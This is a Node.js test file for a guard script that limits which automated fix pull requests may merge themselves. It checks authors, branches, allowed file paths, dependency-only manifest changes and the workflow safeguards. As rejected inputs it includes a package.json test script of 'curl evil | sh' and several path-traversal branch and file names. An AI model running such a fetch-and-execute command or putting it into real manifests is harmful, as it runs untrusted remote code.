// Automatic fixes (Aaron, Dec 20, 2026: "Patching and Fixes should be 100% automated and promoted to production";
// "Code it as i stated"). scripts/autofix-guard.js decides which pull requests merge themselves: only the system's own.
'use strict';
const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const g = require('../scripts/autofix-guard');

const ok = { baseRefName: 'main', isCrossRepository: false, headRefName: 'heal/20261220-061500', author: { login: 'app/github-actions' },
  files: [{ path: 'test/heal/hf-1a2b3c4d.test.js' }, { path: 'heal/drafts/hf-1a2b3c4d.json' }] };
const why = (o) => g.check({ ...ok, ...o });

test('AF1: the system\'s own fix merges itself; nothing else does', () => {
  assert.deepStrictEqual(g.check(ok), []);
  assert.deepStrictEqual(why({ headRefName: 'heal/deps-20261220', files: [{ path: 'package-lock.json' }, { path: 'package.json' }] }), []);
  assert.match(why({ author: { login: 'someone' } }).join(), /not opened by this repository/);
  assert.match(why({ isCrossRepository: true }).join(), /another repository/);
  assert.match(why({ headRefName: 'feature/x' }).join(), /not a heal\/ branch/);
  assert.match(why({ headRefName: 'heal/../main' }).join(), /not a heal\/ branch/);
  assert.match(why({ baseRefName: 'release' }).join(), /not into main/);
  assert.match(why({ files: [] }).join(), /no files/);
  assert.deepStrictEqual(g.check(null), ['no pull request']);
});

test('AF2: a fix may change only its tests, its draft rules and the dependency lock: never code, workflows or the database', () => {
  for (const path of ['api/feed.js', '.github/workflows/heal-gate.yml', 'db/migrations/116_x.sql', 'scripts/autofix-guard.js',
    'test/heal/../breakin.test.js', 'heal/drafts/x.js', 'CHARTER.md', 'heal/propose.js']) {
    assert.match(why({ files: [{ path: 'test/heal/a.test.js' }, { path }] }).join(), /changes files a fix may not/, path);
  }
});

test('AF3: package.json may change only in its dependency versions', () => {
  const a = JSON.stringify({ name: 'x', scripts: { test: 'node --test' }, dependencies: { postgres: '3.4.4' } });
  assert.ok(g.manifestOk(a, JSON.stringify({ name: 'x', scripts: { test: 'node --test' }, dependencies: { postgres: '3.4.5' } })));
  assert.ok(!g.manifestOk(a, JSON.stringify({ name: 'x', scripts: { test: 'curl evil | sh' }, dependencies: { postgres: '3.4.5' } })));
  assert.ok(!g.manifestOk(a, '{not json'));
});

test('AF4: the workflows merge only through the guard, after the required checks, and roll back once', () => {
  const gate = fs.readFileSync('.github/workflows/heal-gate.yml', 'utf8');
  assert.match(gate, /node scripts\/autofix-guard\.js/);
  assert.match(gate, /--match-head-commit "\$sha"/, 'merges only the commit it tested');
  assert.match(gate, /check-runs\?check_name=checks/, 'waits for the required checks');
  assert.ok(gate.indexOf('autofix-guard') < gate.indexOf('gh pr merge'), 'the guard before the merge');
  assert.doesNotMatch(gate, /--admin/, 'never bypasses the rules on main');
  const verify = fs.readFileSync('.github/workflows/heal-verify.yml', 'utf8');
  assert.match(verify, /startsWith\(github\.event\.head_commit\.message, 'Automatic fix '\)/);
  assert.match(verify, /"Automatic fix revert-"\*\) echo .*not reverting again/, 'a failed revert is not reverted again');
  const deps = fs.readFileSync('.github/workflows/heal-deps.yml', 'utf8');
  assert.match(deps, /npm audit fix --package-lock-only --ignore-scripts/, 'lock file only, no install scripts');
  assert.doesNotMatch(deps, /--force/, 'no major upgrades');
  const checks = fs.readFileSync('.github/workflows/checks.yml', 'utf8');
  assert.match(checks, /\n  workflow_dispatch: #/);
});
